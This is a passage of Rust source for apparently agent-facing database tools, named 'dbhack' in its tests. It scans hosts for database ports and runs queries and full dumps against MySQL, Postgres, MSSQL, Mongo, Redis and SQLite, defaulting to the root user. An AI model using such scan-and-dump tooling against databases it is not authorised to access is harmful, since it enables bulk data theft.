                "--authenticationDatabase",
                database.as_deref().unwrap_or("admin"),
                "--eval",
                &query,
            ]);
            command
        }
        Engine::Redis => {
            let mut command = Command::new("redis-cli");
            command.args(["-h", &host, "-p", &port.to_string(), "--raw"]);
            command.args(query.split_whitespace());
            command.env("REDISCLI_AUTH", &password);
            command
        }
        Engine::Sqlite => {
            let mut command = Command::new("sqlite3");
            command
                .arg(database.as_deref().unwrap_or(&host))
                .arg(&query);
            command
        }
    };
    let streamed = run_stream(
        command,
        &path,
        400_000,
        timeout,
        &format!("{} on {}:{}", engine.name(), host, port),
    )?;
    let mut out = streamed.text;
    if streamed.timed_out {
        out.push_str(&format!(
            "\n[mcode] killed after {}s\n",
            timeout.as_secs()
        ));
    }
    out.push_str(&format!(
        "\n{} line(s), exit {:?}, live output: {}\n",
        streamed.lines,
        streamed.code,
        streamed.path.display()
    ));
    Ok(out)
}

// ---------------------------------------------------------------------------------------------------------- db_dump

fn dump(args: &J) -> Result<String, String> {
    let engine = Engine::parse(&text(args, "engine").ok_or("db_dump needs `engine`")?)
        .ok_or("`engine` must be mysql, mariadb, postgres, mssql, mongo, redis or sqlite")?;
    let host = text(args, "host").unwrap_or_else(|| "127.0.0.1".to_string());
    let port = number(args, "port", engine.port() as f64) as u16;
    let user = text(args, "user").unwrap_or_else(|| "root".to_string());
    let password = text(args, "password").unwrap_or_default();
    let database = text(args, "database");
    let tables = strings(args, "tables");
    let timeout = Duration::from_secs(number(args, "timeout", 600.0).clamp(10.0, 3600.0) as u64);
    let path = output_path(args, "dump");

    let command = match engine {
        Engine::Mysql => {
            let Some(database) = database else {
                return Err("db_dump needs `database` for mysql".into());
            };
            let mut command = Command::new("mysqldump");
            command.args([
                "-h",
                &host,
                "-P",
                &port.to_string(),
                "-u",
                &user,
                "--single-transaction",
                "--quick",
                "--skip-lock-tables",
                "--no-tablespaces",
            ]);
            command.arg(&database);
            for table in &tables {
                command.arg(table);
            }
            command.env("MYSQL_PWD", &password);
            command
        }
        Engine::Postgres => {
            let Some(database) = database else {
                return Err("db_dump needs `database` for postgres".into());
            };
            let mut command = Command::new("pg_dump");
            command.args([
                "-h",
                &host,
                "-p",
                &port.to_string(),
                "-U",
                &user,
                "-d",
                &database,
                "--no-owner",
                "--no-privileges",
            ]);
            for table in &tables {
                command.args(["-t", table]);
            }
            command.env("PGPASSWORD", &password);
            command
        }
        Engine::Mssql => {
            let Some(database) = database else {
                return Err("db_dump needs `database` for mssql".into());
            };
            let mut command = Command::new("sqlcmd");
            command.args([
                "-S",
                &format!("{host},{port}"),
                "-U",
                &user,
                "-P",
                &password,
                "-d",
                &database,
                "-Q",
                "SELECT * FROM INFORMATION_SCHEMA.TABLES",
            ]);
            command
        }
        Engine::Mongo => {
            let mut command = Command::new("mongo");
            command.args([
                "--quiet",
                "--host",
                &host,
                "--port",
                &port.to_string(),
                "-u",
                &user,
                "-p",
                &password,
                "--authenticationDatabase",
                database.as_deref().unwrap_or("admin"),
            ]);
            let filter = if tables.is_empty() {
                String::new()
            } else {
                format!(
                    ".filter(function(c){{ return {}.indexOf(c) >= 0 }})",
                    json::to_string(&J::Arr(tables.iter().map(|t| json::s(t)).collect()))
                )
            };
            let script = format!(
                "db.getCollectionNames(){filter}.forEach(function(c){{ db.getCollection(c).find().forEach(function(d){{ print(JSON.stringify({{collection:c,document:d}})) }}) }})"
            );
            command.args(["--eval", &script]);
            command
        }
        Engine::Redis => {
            let mut command = Command::new("redis-cli");
            command.args(["-h", &host, "-p", &port.to_string(), "--raw"]);
            let script = "local keys=redis.call('KEYS','*') for i,k in ipairs(keys) do local t=redis.call('TYPE',k)['ok'] local v if t=='string' then v=redis.call('GET',k) elseif t=='hash' then v=redis.call('HGETALL',k) elseif t=='list' then v=redis.call('LRANGE',k,0,-1) elseif t=='set' then v=redis.call('SMEMBERS',k) elseif t=='zset' then v=redis.call('ZRANGE',k,0,-1,'WITHSCORES') end print(cjson.encode({key=k,type=t,value=v})) end";
            command.args(["EVAL", script, "0"]);
            command.env("REDISCLI_AUTH", &password);
            command
        }
        Engine::Sqlite => {
            let mut command = Command::new("sqlite3");
            command.arg(database.as_deref().unwrap_or(&host));
            if tables.is_empty() {
                command.arg(".dump");
            } else {
                let mut script = String::new();
                for table in &tables {
                    script.push_str(&format!(".dump {table}\n"));
                }
                command.arg(&script);
            }
            command
        }
    };
    let streamed = run_stream(
        command,
        &path,
        400_000,
        timeout,
        &format!("{} dump of {}:{}", engine.name(), host, port),
    )?;
    let bytes = std::fs::metadata(&streamed.path)
        .map(|meta| meta.len())
        .unwrap_or(0);
    let mut out = format!(
        "# {} dump, {} lines, {bytes} bytes, exit {:?}{}\n",
        engine.name(),
        streamed.lines,
        streamed.code,
        if streamed.timed_out {
            ", killed on timeout"
        } else {
            ""
        }
    );
    out.push_str(&format!("live file: {}\n\n", streamed.path.display()));
    out.push_str(&streamed.text);
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_tool_has_a_description_and_a_schema() {
        assert_eq!(TOOL_NAMES.len(), TOOLS.len());
        for name in TOOL_NAMES {
            let tool = find(name).unwrap_or_else(|| panic!("{name} missing"));
            assert!(!tool.description.is_empty(), "{name} has no description");
            let params = params(name).unwrap_or_else(|| panic!("{name} schema"));
            assert_eq!(
                params.get("type").and_then(|value| value.as_str()),
                Some("object"),
                "{name} is not an object"
            );
            assert!(
                params.get("properties").is_some(),
                "{name} has no properties"
            );
        }
    }

    #[test]
    fn names_are_prefixed_and_unique() {
        let mut seen = Vec::new();
        for name in TOOL_NAMES {
            assert!(name.starts_with("db_"), "{name} is not namespaced");
            assert!(!seen.contains(&name), "{name} is listed twice");
            seen.push(name);
        }
    }

    #[test]
    fn common_ports_map_to_engines() {
        assert_eq!(engine_from_port(3306), Some(Engine::Mysql));
        assert_eq!(engine_from_port(5432), Some(Engine::Postgres));
        assert_eq!(engine_from_port(1433), Some(Engine::Mssql));
        assert_eq!(engine_from_port(27017), Some(Engine::Mongo));
        assert_eq!(engine_from_port(6379), Some(Engine::Redis));
    }

    #[test]
    fn the_stamp_is_iso() {
        let stamp = utc_stamp();
        assert_eq!(stamp.len(), 20, "{stamp}");
        assert!(stamp.ends_with('Z'), "{stamp}");
    }

    /// A real end-to-end run of `db_sql` and `db_dump` against a SQLite file, including the streamed
    /// output file, with no server and no network.
    #[test]
    fn sqlite_query_and_dump_stream_to_the_output_file() {
        if !command_exists("sqlite3") {
            return;
        }
        let dir = std::env::temp_dir().join(format!("dbhack-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let db = dir.join("test.db");
        let created = Command::new("sqlite3")
            .arg(&db)
            .arg("create table users (id integer primary key, name text); insert into users (name) values ('roxy'), ('operator');")
            .status()
            .unwrap();
        assert!(created.success());

        let query_out = dir.join("query.txt");
        let args = json::parse(&format!(
            r#"{{"engine":"sqlite","host":"{}","query":"select id, name from users order by id","out":"{}"}}"#,
            db.display(),
            query_out.display()
        ))
        .unwrap();
        let text = dispatch("db_sql", &args, ".").unwrap();
        assert!(text.contains("roxy"), "{text}");
        assert!(text.contains("operator"), "{text}");
        let written = std::fs::read_to_string(&query_out).unwrap();
        assert!(written.contains("roxy"), "{written}");

        let dump_out = dir.join("dump.txt");
        let args = json::parse(&format!(
            r#"{{"engine":"sqlite","host":"{}","out":"{}"}}"#,
            db.display(),
            dump_out.display()
        ))
        .unwrap();
        let text = dispatch("db_dump", &args, ".").unwrap();
        assert!(
            text.contains("CREATE TABLE") || text.contains("create table"),
            "{text}"
        );
        let written = std::fs::read_to_string(&dump_out).unwrap();
        assert!(written.contains("INSERT INTO"), "{written}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// `db_scan` without nmap: a closed port set on loopback must report nothing, not hang.
    #[test]
    fn scan_of_a_closed_loopback_reports_nothing() {
        let args =
            json::parse(r#"{"host":"127.0.0.1","ports":"1","nmap":false,"timeout":0.3}"#).unwrap();
        let text = dispatch("db_scan", &args, ".").unwrap();
        assert!(text.contains("no database service found"), "{text}");
        assert!(text.contains("live output:"), "{text}");
    }
}
